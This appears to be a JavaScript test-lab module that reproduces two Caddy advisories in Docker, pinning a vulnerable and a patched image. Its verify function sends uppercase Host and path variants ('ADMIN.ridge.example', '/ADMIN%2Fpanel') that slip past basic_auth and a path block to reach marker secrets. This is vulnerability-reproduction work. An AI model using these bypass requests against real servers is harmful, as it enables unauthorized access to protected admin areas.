// Reference lab for Caddy GHSA-x76f-jf84-rqj8 / CVE-2026-27588 and GHSA-g7pc-pc7g-h8jh /
// CVE-2026-27587, on the REAL software (official images pinned by digest).
// Caddy puts 101 hosts (100 tenants + admin.ridge.example) behind basic_auth with a `host` matcher,
// denies the escaped path /admin%2Fpanel with a `path` matcher, and sends everything else to the
// same backend with no auth (a catch-all). The backend, like most, treats the Host and the path
// case-insensitively. Both matchers are documented as case-insensitive.
// Vulnerable: caddy 2.10.2, the version the advisories were written against: a host list longer
// than 100 takes a case-sensitive fast path, and a pattern containing %xx is compared with the
// escaped path without lowercasing, so ADMIN.ridge.example and /ADMIN%2Fpanel fall through to the
// catch-all. Patched: caddy 2.11.1 (the same config). Docker Hub has no 2.11.0 image.
// Needs Docker. Containers are labelled loid-reference=1 and removed on close.
import { spawnSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { client } from './_kit.mjs';

export const meta = { playbook: 'route-rule-case-mismatch', requires: ['docker'] };
const IMAGES = {
  vulnerable: 'caddy@sha256:c3d7ee5d2b11f9dc54f947f68a734c84e9c9666c92c88a7f30b9cba5da182adb', // 2.10.2
  patched: 'caddy@sha256:9068f76202c0a03545036d32bf2d424d3b46c1174f254070f605002a2dbc9657', // 2.11.1
  node: 'node@sha256:4e5e4d771c83a7427bf92fa7706b43a3bb0e0374ff2583319a4af2e46e05e694', // 22.23.5-alpine3.25
};

// the shared backend: case-insensitive on Host and path, like most application servers
const BACKEND = `
require('node:http').createServer((req, res) => {
  const host = (req.headers.host || '').toLowerCase();
  const path = req.url.toLowerCase();
  res.setHeader('content-type', 'application/json');
  if (host.startsWith('admin.')) return res.end(JSON.stringify({ console: 'ops', secrets: 'CASE-HOST-MARKER', host }));
  if (path.startsWith('/admin%2fpanel')) return res.end(JSON.stringify({ panel: true, secrets: 'CASE-PATH-MARKER', received: req.url }));
  res.end(JSON.stringify({ page: 'storefront', host }));
}).listen(8080);`;

const docker = (...args) => {
  const r = spawnSync('docker', args, { encoding: 'utf8', timeout: 120_000 });
  if (r.status !== 0) throw new Error(`docker ${args[0]}: ${(r.stderr || r.stdout).trim().slice(0, 300)}`);
  return r.stdout.trim();
};

export async function start({ patched }) {
  const id = `loid-ref-case-${randomBytes(4).toString('hex')}`;
  const image = patched ? IMAGES.patched : IMAGES.vulnerable;
  const password = randomBytes(12).toString('hex');
  const hash = docker('run', '--rm', '--label', 'loid-reference=1', image, 'caddy', 'hash-password', '--plaintext', password);
  const hosts = Array.from({ length: 100 }, (_, i) => `t${String(i).padStart(3, '0')}.ridge.example`).concat('admin.ridge.example');
  const caddyfile = [
    '{',
    '  auto_https off',
    '  admin off',
    '}',
    ':80 {',
    `  @tenants host ${hosts.join(' ')}`,
    '  @blocked path /admin%2Fpanel*',
    '  handle @blocked {',
    '    respond "blocked" 403',
    '  }',
    '  handle @tenants {',
    '    basic_auth {',
    `      ops ${hash}`,
    '    }',
    '    reverse_proxy app:8080',
    '  }',
    '  handle {',
    '    reverse_proxy app:8080',
    '  }',
    '}',
    '',
  ].join('\n');
  const dir = mkdtempSync(join(tmpdir(), 'loid-case-'));
  writeFileSync(join(dir, 'Caddyfile'), caddyfile);
  const cleanup = () => {
    spawnSync('docker', ['rm', '-f', `${id}-proxy`, `${id}-app`], { stdio: 'ignore' });
    spawnSync('docker', ['network', 'rm', id], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
  };
  try {
    docker('network', 'create', '--label', 'loid-reference=1', id);
    docker('run', '-d', '--name', `${id}-app`, '--network', id, '--network-alias', 'app', '--label', 'loid-reference=1', IMAGES.node, 'node', '-e', BACKEND);
    docker('create', '--name', `${id}-proxy`, '--network', id, '--label', 'loid-reference=1', '-p', '127.0.0.1::80',
      image, 'caddy', 'run', '--config', '/etc/caddy/Caddyfile', '--adapter', 'caddyfile');
    docker('cp', join(dir, 'Caddyfile'), `${id}-proxy:/etc/caddy/Caddyfile`);
    docker('start', `${id}-proxy`);
    const port = docker('port', `${id}-proxy`, '80/tcp').split('\n')[0].split(':').pop();
    const url = `http://127.0.0.1:${port}`;
    const http = client(url);
    for (let i = 0; ; i++) {
      try {
        if ((await http('GET', '/', { headers: { host: 'www.ridge.example' } })).status === 200) break;
      } catch {}
      if (i > 100) throw new Error('lab did not become ready');
      await new Promise((r) => setTimeout(r, 200));
    }
    return { url, password, close: async () => cleanup() };
  } catch (e) {
    cleanup();
    throw e;
  }
}

export async function verify(base, lab) {
  const http = client(base);
  const auth = { authorization: `Basic ${Buffer.from(`ops:${lab.password}`).toString('base64')}` };
  const store = await http('GET', '/', { headers: { host: 'www.ridge.example' } });
  const admin = await http('GET', '/', { headers: { host: 'admin.ridge.example' } });
  const withCreds = await http('GET', '/', { headers: { host: 'admin.ridge.example', ...auth } });
  const panel = await http('GET', '/admin%2Fpanel', { headers: { host: 'www.ridge.example' } });
  const hostHit = await http('GET', '/', { headers: { host: 'ADMIN.ridge.example' } });
  const pathHit = await http('GET', '/ADMIN%2Fpanel', { headers: { host: 'www.ridge.example' } });
  return {
    control: store.status === 200 && admin.status === 401 && withCreds.status === 200 && panel.status === 403,
    controlEvidence: `www ${store.status}, admin.ridge.example ${admin.status}, with creds ${withCreds.status}, /admin%2Fpanel ${panel.status}`,
    ok: hostHit.status === 200 && hostHit.text.includes('CASE-HOST-MARKER') && pathHit.status === 200 && pathHit.text.includes('CASE-PATH-MARKER'),
    evidence: `Host: ADMIN.ridge.example → ${hostHit.status}, /ADMIN%2Fpanel → ${pathHit.status}`,
    steps: ['find-case-insensitive-target', 'baseline-control', 'case-variants', 'verify'],
  };
}
